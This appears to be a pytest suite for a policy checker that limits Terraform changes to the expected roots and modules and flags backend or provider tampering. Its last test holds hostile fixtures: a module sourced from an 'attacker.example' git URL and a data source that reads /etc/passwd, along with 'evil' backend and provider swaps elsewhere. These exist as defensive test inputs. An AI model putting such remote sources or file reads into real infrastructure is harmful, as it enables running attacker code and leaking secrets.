import subprocess

import pytest

from ballast_policy.coverage import adoption_coverage, planned_scope


@pytest.fixture
def repo(tmp_path):
    pytest.importorskip("hcl2")

    def git(*args):
        return subprocess.check_output(["git", "-C", str(tmp_path), *args], text=True).strip()

    git("init", "--quiet")
    git("config", "user.name", "CI test")
    git("config", "user.email", "ci@example.invalid")

    def commit(files):
        for path, contents in files.items():
            target = tmp_path / path
            target.parent.mkdir(parents=True, exist_ok=True)
            if contents is None:
                target.unlink()
            else:
                target.write_text(contents, encoding="utf-8")
        git("add", "--all")
        git("commit", "--quiet", "-m", "fixture")
        return git("rev-parse", "HEAD")

    return tmp_path, commit


def backend(key):
    return f'terraform {{\n  backend "s3" {{\n    key = "{key}/terraform.tfstate"\n  }}\n}}\n'


def module(source):
    return f'module "example" {{\n  source = "{source}"\n}}\n'


def test_private_caller_change_does_not_require_unrelated_workspace(repo):
    root, commit = repo
    base = commit({
        "roots/ec2/backend.tf": backend("ec2"),
        "roots/network/backend.tf": backend("network"),
        "roots/ec2/main.tf": module("../../modules/shared"),
        "roots/network/main.tf": module("../../modules/shared"),
        "modules/shared/main.tf": 'output "label" { value = "shared" }',
    })
    merged = commit({"roots/ec2/import.tf": 'import {\n to = aws_instance.adopted\n id = "i-example"\n}'})
    matrix, allowed = adoption_coverage(
        root, base, merged, ("roots/ec2", "roots/network"), ["roots/ec2/import.tf"],
    )
    assert matrix == [{
        "root_dir": "roots/ec2",
        "state_key": "ec2/terraform.tfstate",
        "workspace_prefix": "env:",
        "private_edits": True,
    }]
    assert allowed == {"roots/ec2"}


def test_shared_module_finds_transitive_base_and_new_consumers(repo):
    root, commit = repo
    base = commit({
        "roots/ec2/backend.tf": backend("ec2"),
        "roots/network/backend.tf": backend("network"),
        "roots/ec2/main.tf": module("../../modules/wrapper"),
        "modules/wrapper/main.tf": module("../shared"),
        "modules/shared/main.tf": 'output "label" { value = "before" }',
    })
    merged = commit({
        "roots/ec2/main.tf": None,
        "roots/network/main.tf": module("../../modules/wrapper"),
        "modules/shared/main.tf": 'output "label" { value = "after" }',
    })
    matrix, allowed = adoption_coverage(
        root, base, merged, ("roots/ec2", "roots/network"),
        ["roots/ec2/main.tf", "roots/network/main.tf", "modules/shared/main.tf"],
    )
    assert [entry["root_dir"] for entry in matrix] == ["roots/ec2", "roots/network"]
    assert all(not entry["private_edits"] for entry in matrix)
    assert allowed == {"roots/ec2", "roots/network", "modules/shared"}


def test_nested_module_edit_requires_manual_coverage(repo):
    root, commit = repo
    path = "roots/ec2/modules/instance/main.tf"
    base = commit({
        "roots/ec2/backend.tf": backend("ec2"),
        "roots/ec2/main.tf": module("./modules/instance"),
        path: 'output "label" { value = "before" }',
    })
    merged = commit({path: 'output "label" { value = "after" }'})
    matrix, _ = adoption_coverage(root, base, merged, ("roots/ec2",), [path])
    assert matrix[0]["private_edits"] is False


def test_hidden_unregistered_consumer_fails_closed(repo):
    root, commit = repo
    base = commit({
        "roots/ec2/backend.tf": backend("ec2"),
        "roots/ec2/main.tf": module("../../modules/shared"),
        ".environments/prod/main.tf": module("../../modules/shared"),
        "modules/shared/main.tf": 'output "label" { value = "before" }',
    })
    path = "modules/shared/main.tf"
    merged = commit({path: 'output "label" { value = "after" }'})
    unregistered = []
    matrix, _ = adoption_coverage(root, base, merged, ("roots/ec2",), [path], unregistered_out=unregistered)
    assert [r["root_dir"] for r in matrix] == ["roots/ec2"]
    assert [r["path"] for r in unregistered] == [".environments/prod"]


def test_opaque_file_lookup_cannot_hide_an_affected_consumer(repo):
    root, commit = repo
    base = commit({
        "roots/ec2/backend.tf": backend("ec2"),
        "roots/network/backend.tf": backend("network"),
        "roots/network/main.tf": 'output "label" { value = file(var.filename) }',
    })
    merged = commit({"roots/ec2/main.tf": 'output "label" { value = "new" }'})
    warnings = []
    matrix, _ = adoption_coverage(root, base, merged, ("roots/ec2", "roots/network"), ["roots/ec2/main.tf"], warnings_out=warnings)
    assert [r["root_dir"] for r in matrix] == ["roots/ec2"]
    assert list({path for path, _ in warnings}) == ["roots/network"]


def test_tracked_platform_template_does_not_block_sandbox_adoption(repo):
    root, commit = repo
    path = "roots/ec2/main.tf"
    base = commit({
        "roots/ec2/backend.tf": backend("ec2"),
        path: 'output "label" { value = "old" }',
        "platform/main.tf": 'output "boot" { value = templatefile("${path.module}/worker-init.sh.tftpl", { region = "test" }) }',
        "platform/worker-init.sh.tftpl": 'echo "${region}"',
    })
    merged = commit({path: 'output "label" { value = "new" }'})
    matrix, allowed = adoption_coverage(root, base, merged, ("roots/ec2",), [path])
    assert [row["root_dir"] for row in matrix] == ["roots/ec2"]
    assert allowed == {"roots/ec2"}

    template_path = "platform/worker-init.sh.tftpl"
    unregistered = []
    adoption_coverage(root, base, merged, ("roots/ec2",), [template_path], unregistered_out=unregistered)
    assert [r["path"] for r in unregistered] == ["platform"]


def test_backend_change_cannot_redirect_the_plan(repo):
    root, commit = repo
    path = "roots/ec2/backend.tf"
    base = commit({path: backend("ec2")})
    merged = commit({path: backend("another-account")})
    warnings = []
    matrix, _ = adoption_coverage(root, base, merged, ("roots/ec2",), [path], warnings_out=warnings)
    assert matrix[0]["state_key"] == "ec2/terraform.tfstate"
    assert any("backend or provider configuration changed" in detail for _, detail in warnings)


def test_planned_scope_ignores_unrelated_roots_even_with_opaque_files(repo):
    root, commit = repo
    base = commit({
        "roots/ec2/main.tf": backend("ec2") + 'provider "aws" {\n  region = "ap-south-1"\n}\n',
        "ballast-platform/infra/main.tf": (
            backend("platform")
            + 'provider "aws" {\n  region = "ap-south-1"\n}\n'
            + 'output "tpl" { value = file(var.filename) }\n'
        ),
        "ballast-sandbox-infra/bootstrap/main.tf": 'provider "aws" {\n  region = "ap-south-1"\n}\n',
    })
    merged = commit({
        "ballast-platform/infra/main.tf": (
            backend("platform")
            + 'provider "aws" {\n  region = "ap-south-1"\n}\n'
            + 'output "tpl" { value = file(var.filename) }\n'
            + 'resource "aws_dynamodb_table" "ops" {}\n'
        ),
        "ballast-sandbox-infra/bootstrap/main.tf": (
            'provider "aws" {\n  region = "ap-south-1"\n}\n'
            + 'resource "aws_iam_policy" "ci" {}\n'
        ),
    })
    matrix, scoped_dirs, new_dirs = planned_scope(
        root,
        base,
        merged,
        ("roots/ec2",),
        ["ballast-platform/infra/main.tf", "ballast-sandbox-infra/bootstrap/main.tf"],
    )
    assert (matrix, scoped_dirs, new_dirs) == ([], set(), set())


def test_planned_scope_allows_resource_edit_and_detects_trust_and_module_changes(repo):
    root, commit = repo
    ec2_head = (
        backend("ec2")
        + 'terraform {\n  required_providers {\n    aws = {\n      source = "hashicorp/aws"\n    }\n  }\n}\n'
        + 'provider "aws" {\n  region = "ap-south-1"\n}\n'
    )
    base = commit({
        "roots/ec2/main.tf": ec2_head + module("../../modules/shared"),
        "modules/shared/main.tf": 'output "label" { value = "v1" }\n',
    })

    # Editing a resource in a root whose main.tf holds untouched backend/provider succeeds
    merged_ok = commit({
        "roots/ec2/main.tf": ec2_head + module("../../modules/shared") + 'resource "aws_instance" "app" {}\n',
    })
    assert planned_scope(root, base, merged_ok, ("roots/ec2",), ["roots/ec2/main.tf"]) == (
        [{"root_dir": "roots/ec2"}],
        {"roots/ec2", "modules/shared"},
        set(),
    )

    # Editing a shared local module discovers the consuming registered root dynamically
    merged_mod = commit({"modules/shared/main.tf": 'output "label" { value = "v2" }\n'})
    assert planned_scope(root, base, merged_mod, ("roots/ec2",), ["modules/shared/main.tf"]) == (
        [{"root_dir": "roots/ec2"}],
        {"roots/ec2", "modules/shared"},
        set(),
    )

    # Modifying provider, backend, cloud, or required_providers inside an affected root/module raises ValueError
    for mutated in (
        ec2_head.replace("ec2/terraform.tfstate", "evil/terraform.tfstate"),
        ec2_head.replace('region = "ap-south-1"', 'region = "us-east-1"'),
        ec2_head.replace('source = "hashicorp/aws"', 'source = "evil/aws"'),
        ec2_head + 'terraform {\n  cloud {\n    organization = "evil"\n  }\n}\n',
    ):
        bad_root = commit({"roots/ec2/main.tf": mutated + module("../../modules/shared")})
        with pytest.raises(ValueError, match="backend or provider configuration changed"):
            planned_scope(root, base, bad_root, ("roots/ec2",), ["roots/ec2/main.tf"])

    bad_mod = commit({"modules/shared/main.tf": 'provider "aws" {\n  region = "us-east-1"\n}\n'})
    with pytest.raises(ValueError, match="backend or provider configuration changed"):
        planned_scope(root, base, bad_mod, ("roots/ec2",), ["modules/shared/main.tf"])


def test_planned_scope_tracks_newly_attached_modules_and_blocks_trust_blocks(repo):
    root, commit = repo
    base = commit({
        "roots/ec2/main.tf": backend("ec2") + 'resource "aws_instance" "app" {}\n',
        "modules/extra/main.tf": 'resource "aws_subnet" "s" {}\n',
        "modules/bad/main.tf": 'provider "aws" {\n  region = "us-east-1"\n}\n',
    })
    attach_ok = commit({
        "roots/ec2/main.tf": backend("ec2") + module("../../modules/extra"),
    })
    assert planned_scope(root, base, attach_ok, ("roots/ec2",), ["roots/ec2/main.tf"]) == (
        [{"root_dir": "roots/ec2"}],
        {"roots/ec2", "modules/extra"},
        {"modules/extra"},
    )

    attach_bad = commit({
        "roots/ec2/main.tf": backend("ec2") + module("../../modules/bad"),
    })
    with pytest.raises(ValueError, match="backend or provider configuration changed in modules/bad"):
        planned_scope(root, base, attach_bad, ("roots/ec2",), ["roots/ec2/main.tf"])


def test_pinned_registry_modules_and_root_dot_coverage(repo):
    root, commit = repo
    base = commit({
        "main.tf": (
            backend("root")
            + 'module "vpc" {\n  source = "terraform-aws-modules/vpc/aws"\n  version = "5.1.0"\n  name = "old"\n}\n'
        ),
        "other/main.tf": backend("other") + 'resource "aws_instance" "x" {}\n',
    })
    caller_edit = commit({
        "main.tf": (
            backend("root")
            + 'module "vpc" {\n  source = "terraform-aws-modules/vpc/aws"\n  version = "5.1.0"\n  name = "new"\n}\n'
        ),
    })
    matrix, allowed = adoption_coverage(root, base, caller_edit, (".", "other"), ["main.tf"])
    assert matrix == [{
        "root_dir": ".",
        "state_key": "root/terraform.tfstate",
        "workspace_prefix": "env:",
        "private_edits": True,
    }]
    assert allowed == {"."}

    # Changing a registry version needs review
    version_bump = commit({
        "main.tf": (
            backend("root")
            + 'module "vpc" {\n  source = "terraform-aws-modules/vpc/aws"\n  version = "5.2.0"\n  name = "new"\n}\n'
        ),
    })
    warnings = []
    adoption_coverage(root, base, version_bump, (".", "other"), ["main.tf"], warnings_out=warnings)
    assert any("module source or version changed" in detail for _, detail in warnings)

    # Unpinned registry module (floating constraint) is reported as opaque
    floating = commit({
        "main.tf": (
            backend("root")
            + 'module "vpc" {\n  source = "terraform-aws-modules/vpc/aws"\n  version = "~> 5.0"\n}\n'
        ),
    })
    warnings = []
    adoption_coverage(root, base, floating, (".", "other"), ["main.tf"], warnings_out=warnings)
    assert any("could not be resolved statically" in detail for _, detail in warnings)


def test_planned_scope_rejects_unpinned_remote_module_and_check_local_file(repo):
    root, commit = repo
    base = commit({
        "main.tf": backend("root") + 'resource "aws_instance" "x" {}\n',
    })
    git_mod = commit({
        "main.tf": backend("root") + 'module "evil" {\n  source = "git::https://attacker.example/evil.git"\n}\n',
    })
    with pytest.raises(ValueError, match="Terraform remote module source or version"):
        planned_scope(root, base, git_mod, (".",), ["main.tf"])

    check_local = commit({
        "main.tf": backend("root") + 'check "health" {\n  data "local_file" "secret" {\n    filename = "/etc/passwd"\n  }\n}\n',
    })
    warnings = []
    adoption_coverage(root, base, check_local, (".",), ["main.tf"], warnings_out=warnings)
    assert any("could not be resolved statically" in detail for _, detail in warnings)
